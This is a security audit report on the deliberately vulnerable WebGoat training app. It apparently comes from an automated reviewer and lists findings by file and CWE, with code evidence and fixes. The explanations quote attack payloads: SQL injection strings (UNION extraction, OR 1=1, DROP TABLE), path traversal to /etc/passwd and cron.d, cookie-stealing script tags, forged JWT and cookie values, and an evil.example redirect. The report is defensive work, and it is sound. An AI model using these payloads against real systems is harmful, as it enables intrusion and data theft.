- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
...
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
```
- **Explanation**: The HS512 signing key is a hardcoded, publicly known, low-entropy value (`victory`, base64-encoded) embedded in the source. Any attacker who reads the source (or guesses the trivial password) can forge arbitrary tokens, e.g. a token with `{"admin":"true","user":"Tom"}`, and call `POST /JWT/votings` to reset all votes, or impersonate any user. The key is also used as a raw string rather than a `SecretKey`/`Keys.hmacShaKeyFor` byte array, so the effective entropy is that of the 7-character password, making offline brute-forcing trivial as well.

### [MEDIUM] Authentication cookie missing HttpOnly / Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie in HTTPS Session Without 'Secure' Attribute)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The session/JWT cookie is created without `setHttpOnly(true)` and without `setSecure(true)`. Any XSS on the site (or a network attacker on plaintext HTTP) can read `document.cookie` and exfiltrate the bearer token, which is sufficient to impersonate the user or, given the weak key, to mint an admin token.

### [MEDIUM] Substring-based username validation permits authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-697 (Incorrect Comparison)
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains` performs a substring match, so any single character of `"TomJerrySylvester"` (e.g. `user=T`) is accepted as a valid login and yields a signed token. The same check is reused for authorization in `getVotes` and `vote`, so a token issued for `user=T` grants the privileged `UserView` data and voting rights. A set-based exact comparison (`Set.of("Tom","Jerry","Sylvester")`) is required.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT `kid` header lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
  final String kid = (String) header.get("kid");
  try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the attacker-controlled JWT header and concatenated into a SQL statement without any parameterization or escaping. An attacker can craft a token whose header contains a `kid` such as `' UNION SELECT '<base64 key>' -- ` to inject arbitrary SQL, allowing them to return a key of their choosing (e.g., a key they generated) and thereby forge a valid signature for arbitrary claims (e.g., `username=Tom`), bypassing the intended authentication/authorization check. The injected query is also able to modify data (stacked statements) depending on the DB driver configuration. The fix is to use a `PreparedStatement` with a bound parameter for `id`.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential (admin password) written to application log
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated administrative password is emitted verbatim (only Base64-encoded, which is an encoding and not a protection) to the application log at INFO level. Any principal with read access to the log stream — log aggregation/SIEM operators, shared log files, misconfigured log shipping, or an attacker who achieves log injection/reading (the very attack this lesson demonstrates) — can recover the credential and authenticate as `Admin` via `/LogSpoofing/log-bleeding`. Secrets should never be logged; if a hint is required, it should be delivered out-of-band (e.g., to the authenticated user) rather than persisted in logs.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Incomplete newline sanitization allows log injection via carriage return
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
```
- **Explanation**: The only neutralization applied to the user-controlled `username` before it is written to the application log is the removal of the line feed character `\n`. The carriage return `\r` is left untouched, and it is not stripped by the subsequent `<p>`/`<div>` blacklist either. A request such as `username=admin%0D%0A[ERROR] Invalid password for user admin` (or `admin\r\n2024-01-01 INFO admin logged in`) therefore reaches the log sink with embedded control characters. Most terminal- and file-based log viewers interpret `\r` as "return to start of line", so the attacker can overwrite previously written log content, forging or hiding log entries (e.g. masking a failed authentication as a successful one) — exactly the log-spoofing impact this lesson is meant to prevent. The fix is to strip/reject all CR, LF and other control characters (e.g. `username.replaceAll("[\\r\\n\\t]", "")` or a strict allow-list of characters) rather than converting only `\n` into markup.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash computed with a single fast SHA-256 pass and a static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
    protected String genUserHash(String username, String password, String passwordSalt)
        throws Exception {
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
    }
```
- **Explanation**: The user hash is derived with a single iteration of SHA-256 over `password + passwordSalt + username`. SHA-256 is a fast general-purpose digest, not a password hashing function: on modern GPUs an attacker who obtains the stored `userHash` values (e.g. via the missing access control flaw this class is part of, or via a database dump) can test billions of candidate passwords per second. The salt is static and shared across all users, so the same password always yields the same hash for a given username, enabling precomputation/rainbow-table style attacks and cross-user correlation. The username is also mixed into the hash, which leaks the fact that the same password is reused across accounts. Additionally, the constructor swallows any exception and stores the literal string `"Error generating user hash"`, so a hashing failure silently produces a constant, publicly known value that would match any account whose hashing also failed. Remediation: use a dedicated password hashing KDF (bcrypt, scrypt, Argon2id, PBKDF2 with a high iteration count) with a per-user random salt, and fail closed (throw) rather than storing a constant placeholder.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded password salts stored in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The salts used for password hashing are published as `public static final` constants in the source tree, so they are known to anyone with access to the repository or the deployed artifact. A salt's purpose is to be unique and secret per user; a fixed, globally known salt means identical passwords produce identical hashes across all accounts, enabling precomputation/rainbow-table attacks and cross-user hash matching. The values are also weak, fixed strings rather than randomly generated per-user values. Note that this is intentionally insecure teaching material for the WebGoat "Missing Function Access Control" lesson, so the practical risk is limited to the training environment; in any real application the same pattern would be a genuine cryptographic weakness.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing function-level access control on user creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
    } catch (Exception ex) {
      log.error("Error creating new User", ex);
      return null;
    }
```
- **Explanation**: The `addUser` handler performs no authorization check at all — it does not resolve the current user (no `@CurrentUsername`) and does not verify any role/permission before persisting the attacker-supplied `User` object. Any authenticated (or even unauthenticated, depending on the app's filter chain) caller can POST a JSON body to `/access-control/users` or `/access-control/users-admin-fix` and create arbitrary accounts, including accounts with administrator privileges if the `User` deserialized from the request body carries an `admin` flag/role. The endpoint is also mapped to the `-admin-fix` path, which is supposed to be the "fixed" variant (compare `usersFixed()` at line 65, which does check `currentUser.isAdmin()`), so the fix is bypassed entirely by simply posting to the same path. The mass-assignment of the full `User` object from the request body additionally allows overwriting fields such as `username`, `password`, `role`/`admin` and `enabled` of existing records. Impact: privilege escalation and full account takeover of the application.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated redirect target
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/OpenRedirect/realRedirect")
    public ModelAndView real(@RequestParam("url") String url) {
      // Intentionally vulnerable: no validation
      return new ModelAndView("redirect:" + url);
    }
```
- **Explanation**: The `url` request parameter is concatenated directly into the `redirect:` view name with no allow-list, scheme check, or same-origin validation. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example/phish` (or `//evil.example`) and the server will issue a 302 redirect to the attacker-controlled host, enabling phishing and credential theft. The endpoint is reachable by any unauthenticated/unprivileged user and can also be abused for redirect-based malware distribution. Fix: validate the target against an allow-list of trusted hosts/schemes and reject absolute/protocol-relative URLs.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path traversal via unsanitized `fullName` parameter in profile upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39`
- **CWE**: CWE-22
- **Evidence**:
```java
    @PostMapping(
        value = "/PathTraversal/profile-upload",
        consumes = ALL_VALUE,
        produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult uploadFileHandler(
        @RequestParam("uploadedFile") MultipartFile file,
        @RequestParam(value = "fullName", required = false) String fullName,
        @CurrentUsername String username) {
      return super.execute(file, fullName, username);
    }
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is passed verbatim to `ProfileUploadBase.execute(...)`, which uses it to build the destination path of the uploaded file (the base class resolves it against the WebGoat home directory without canonicalizing or restricting it to a safe subdirectory). An authenticated user can submit `fullName=../../../../etc/cron.d/evil` (or an absolute path such as `/tmp/x`) together with an uploaded file, causing the server to write the attacker-supplied content to an arbitrary location outside the intended upload directory. This allows overwriting configuration/authorized-keys files or planting executable content, leading to remote code execution. The controller performs no validation, normalization, or containment check on `fullName` before delegating, so the traversal reaches the filesystem write unchecked.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile picture upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken directly from the client-supplied multipart filename/parameter and concatenated into a `File` path with no sanitization (no `FilenameUtils.getName()`, no canonical-path containment check). A value such as `../../../../../../tmp/evil.jsp` or `../../../webapps/ROOT/shell.jsp` escapes `uploadDirectory`, and the attacker-controlled bytes are written to that location with `createNewFile()`/`FileCopyUtils.copy`. This yields arbitrary file write outside the intended upload directory, potentially leading to remote code execution (e.g. dropping a JSP/WAR into the servlet container's webapps directory) or overwriting configuration files. The `attemptWasMade()` check only *detects* the traversal after the write has already occurred, so it does not prevent exploitation. The same untrusted `username` value is also concatenated into the directory path at line 70/103, allowing traversal out of the `PathTraversal` folder.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization allows directory traversal via nested sequences
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The sanitization performs a single, non-recursive removal of the literal substring `../`. Because the replacement is not applied repeatedly, an attacker can supply a payload where the traversal sequence is reconstructed after removal, e.g. `....//....//....//etc/passwd` — removing the inner `../` occurrences leaves `../../../etc/passwd`. Likewise `..%2f` style or `..\/` variants (depending on downstream normalization) and payloads such as `..././` can defeat the filter. The resulting filename is passed to the base class which writes the uploaded file relative to the profile directory, allowing arbitrary file write/overwrite outside the intended directory (e.g. overwriting JSP/HTML files or configuration in the WebGoat home directory), leading to remote code execution or data tampering. A correct fix must canonicalize the path and verify it stays within the target base directory (e.g. `Paths.get(base).resolve(name).normalize().startsWith(base)`), or reject any path containing `..` segments.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded dot sequences bypassing the query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist is applied to the *raw* query string, while the file path is built from the *decoded* parameter value. A request such as `GET /PathTraversal/random-picture?id=%2e%2e%2fpath-traversal-secret.jpg` has a query string of `id=%2e%2e%2fpath-traversal-secret.jpg`, which contains neither `..` nor `/`, so the filter passes. `request.getParameter("id")` then decodes it to `../path-traversal-secret.jpg`, and `new File(catPicturesDirectory, "../path-traversal-secret.jpg")` resolves outside the intended `cats` directory. The subsequent check only inspects `getName()` (the last path element), so the file `path-traversal-secret.jpg` — which lives in the parent directory and is explicitly served by the `contains("path-traversal-secret.jpg")` branch — is returned to the attacker. The same technique (`%2e%2e%5c` on Windows, or encoded separators) allows reading arbitrary files readable by the server process, e.g. `id=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd` (the `.jpg` suffix limits the target, but any file ending in `.jpg`/with a null-byte-free trick, or via the directory-listing branch, is exposed). The validation must be performed on the decoded, canonicalized path and the resolved path must be verified to stay inside `catPicturesDirectory`.

### [MEDIUM] Unauthenticated directory listing disclosure on missing file
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested picture does not exist, the handler returns the full list of files in the parent directory of the resolved path. Because the `id` parameter is attacker-controlled and traversal is possible (see above), an attacker can point `id` at any non-existent path and receive the directory listing of that directory, disclosing server filesystem structure and file names (e.g. configuration files, secrets, deployment artifacts). This is an information-disclosure oracle that also aids further exploitation.

### [LOW] Non-constant-time comparison of the assignment secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:84`
- **CWE**: CWE-208
- **Evidence**:
```java
if (Sha512DigestUtils.shaHex(username).equalsIgnoreCase(secret)) {
```
- **Explanation**: `String.equalsIgnoreCase` short-circuits on the first differing character, so the response time varies with the number of matching leading characters of the SHA-512 hex digest of the username. A remote attacker can recover the digest byte-by-byte with a timing side channel and then submit it to `/PathTraversal/random` to solve the assignment. A constant-time comparison (e.g. `MessageDigest.isEqual`) should be used.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: arbitrary file write via unvalidated zip entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The entry name from the uploaded archive is used directly to build the destination path with no canonicalization or containment check against the extraction directory. A crafted zip containing an entry named `../../../../etc/cron.d/evil` (or an absolute path such as `/tmp/x`) causes `Files.copy` to write outside `tmpZipDirectory`, overwriting arbitrary files writable by the server process (e.g. web application files, startup scripts, cron jobs), leading to remote code execution. The fix is to resolve the target and verify it starts with the canonical extraction directory path before copying.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via unsigned, reversibly-encoded session cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The `spoof_auth` cookie is nothing more than the username encoded with a reversible algorithm (`EncDec.encode`/`decode`, i.e. Base64-style encoding) and carries no signature, MAC, server-side session identifier, or expiry. Anyone who can obtain the cookie for a low-privilege account (e.g. `webgoat`) can simply re-encode the string `tom` and set `spoof_auth=<base64("tom")>` in the browser, and `cookieLoginFlow()` will decode it, find `tom` in the `users` map and return `success(this)` — full authentication bypass / privilege escalation to the `tom` account without knowing the password. The same weakness allows forging cookies for any user in the map. The cookie is also accepted indefinitely (no server-side state, no expiry check), so it cannot be revoked.

### [MEDIUM] Hardcoded credentials stored in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Usernames and plaintext passwords (including the privileged `tom` account password `apasswordfortom`) are hardcoded in the source and compiled into the artifact. Anyone with read access to the repository, the built JAR, or a decompiled copy of the deployment can authenticate as `admin` or `tom` directly through the credentials login flow, and the same map is used to validate forged cookies.

### [MEDIUM] Authentication cookie missing HttpOnly and SameSite attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-1275 (Sensitive Cookie with Improper SameSite Attribute)
- **Evidence**:
```java
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The cookie is flagged `Secure` but not `HttpOnly` and not `SameSite`. Because it is readable by JavaScript, any XSS in the application (or a malicious subdomain/extension) can exfiltrate the credential and replay it, and the absence of `SameSite` allows the cookie to be sent on cross-site requests, enabling CSRF-style abuse of the cookie-based authentication path.

### [MEDIUM] Reflected XSS through unescaped cookie value echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
  private static final String COOKIE_INFO =
      "Cookie details for user %s:<br />" + COOKIE_NAME + "=%s";
...
        return failed(this)
            .feedback("spoofcookie.cookie-login")
            .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
            .build();
```
- **Explanation**: The raw, attacker-controlled cookie value is interpolated into an HTML-formatted message (`<br />` shows the output is rendered as HTML) with no escaping. A cookie such as `spoof_auth=<valid-base64-of-"webgoat"><script>alert(document.cookie)</script>` decodes to a valid username (the decoder ignores trailing non-alphabet characters) while the echoed value injects script into the page, giving reflected XSS in the context of the authenticated application and allowing theft of the session cookie.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Security-relevant data protected only by reversible, non-cryptographic encoding (cookie forgery)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);

  public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The value that is supposed to be protected (the spoofed-cookie lesson's authentication/role token) is only obfuscated with a fully reversible transformation: lowercase + a static per-JVM salt, string reversal, hex, and Base64. There is no secret key, no HMAC/MAC, and no encryption, so the "integrity" of the token is not protected at all. The salt is a single process-wide constant (`SALT`), identical for every user, so any authenticated low-privilege user can obtain their own encoded cookie, recover the salt and the exact encoding pipeline, and then deterministically forge a cookie for any other identity/role (e.g. `admin`) by replaying the same encode steps. The attacker only needs to reverse the Base64/hex/reverse operations on their own cookie to learn the salt; from there forging arbitrary values is trivial. The result is broken access control / authentication bypass via cookie spoofing. Additionally, `decode()` blindly strips the last `SALT.length()` characters and will throw `StringIndexOutOfBoundsException`/`IllegalArgumentException` on malformed or truncated input, so an attacker-supplied cookie value can trigger unhandled server-side exceptions (denial of service / error-based information leak).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into a SQL statement executed with `Statement.executeQuery`, with no parameterization or escaping. An attacker can inject arbitrary SQL, e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --`, to read arbitrary data from the database (credentials, cookies, other users' records) or manipulate results. The `unionQueryChecker` regex only detects the UNION keyword for grading purposes and provides no protection. The lesson also reflects the raw query and exception messages back to the client, aiding exploitation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery`. An attacker can inject arbitrary SQL, e.g. `action_string=' OR '1'='1` to dump all rows of `access_log`, or use UNION-based injection to extract data from other tables/columns, or stacked/error-based techniques to enumerate the schema. No prepared statement or escaping is used.

### [MEDIUM] Reflected XSS through unescaped exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw JDBC exception message (which contains attacker-controlled input from the injected `action` parameter) is embedded into an HTML response without escaping. A payload such as `action_string=<script>alert(document.cookie)</script>` triggers a SQL error whose message is reflected verbatim into the page, allowing script execution in the victim's browser (session/cookie theft, CSRF token exfiltration). The same pattern occurs at lines 90-92.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL statement text before it is handed to `prepareStatement`. The placeholder mechanism only protects the `Login_Count = ?` part; the appended `userid=` clause is fully attacker-controlled. A request such as `POST /SqlInjection/assignment5b` with `userid=0 OR 1=1 --&login_count=1` alters the query semantics, allowing an attacker to bypass the intended filter and dump arbitrary rows from `user_data` (the lesson even checks for ≥6 returned rows to confirm success). Depending on the JDBC driver, further stacked statements or UNION-based extraction of other tables/columns is possible, leading to unauthorized data access.

### [MEDIUM] Reflected XSS through unescaped user input echoed into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:82`
- **CWE**: CWE-79
- **Evidence**:
```java
return success(this)
    .feedback("sql-injection.5b.success")
    .output("Your query was: " + queryString.replace("?", login_count))
```
- **Explanation**: The raw `userid`/`login_count` values are embedded into the response body that is rendered as HTML by the client. A payload such as `userid=<script>alert(document.cookie)</script>` is reflected verbatim into the output, allowing script execution in the victim's browser context (session/cookie theft, CSRF-style actions). The same pattern occurs in the failure branches at lines 57-61, 89-90, 97, 104 and 110-114, where `sqle.getMessage()` and `e.getMessage()` are also injected unescaped.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string concatenation in employee lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `Statement.executeQuery()`. An attacker can inject arbitrary SQL, e.g. `name=' OR '1'='1' --` to bypass the `auth_tan` check and dump all rows of the `employees` table (including confidential fields such as SSNs/salaries), or use UNION-based injection to read any other table in the database. The same tainted string is also written into the `access_log` table by `log()`, giving a second injection point.

### [MEDIUM] Second-order SQL Injection in access log writer
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  ...
  statement.executeUpdate(logQuery);
}
```
- **Explanation**: The attacker-controlled query text is only sanitized by replacing single quotes with double quotes, which does not neutralize the SQL context — the value remains inside a single-quoted literal, so a double quote is harmless but the surrounding structure is still injectable through the original parameters (e.g. injecting `'); DROP TABLE access_log; --` style payloads that survive the quote replacement). The result is an INSERT statement built from untrusted input, allowing log tampering or arbitrary SQL execution.

### [MEDIUM] Reflected XSS in error feedback output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw SQL exception message (which contains the attacker-supplied query fragments) is embedded into HTML returned to the browser without escaping. A crafted `name` parameter such as `<script>alert(document.cookie)</script>` will be reflected in the driver error message and executed in the user's session context, enabling session hijacking/CSRF-style attacks against the victim.

### [MEDIUM] Stored XSS via unescaped database values rendered as HTML
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Column values retrieved from the database are concatenated into an HTML table without any HTML-encoding. Any attacker-influenced column content (e.g. an employee `first_name`/`last_name` field containing `<img src=x onerror=...>`) is rendered as active HTML/JS in the response, allowing stored XSS that executes in the browser of any user viewing the assignment output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in query construction
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
...
        statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `Statement.execute()` (no parameter binding). An attacker can break out of the quoted literal (e.g. `name = 'x' OR '1'='1` or a UNION/`;`-chained UPDATE) to read or modify arbitrary data in the `employees` table, including other users' `auth_tan` values and salaries. The lesson even relies on the injected statement being able to update rows (the success condition checks that John's salary was raised), so the injection is by design exploitable for data modification. Use `PreparedStatement` with bound parameters instead.

### [LOW] Reflected error message output without HTML escaping
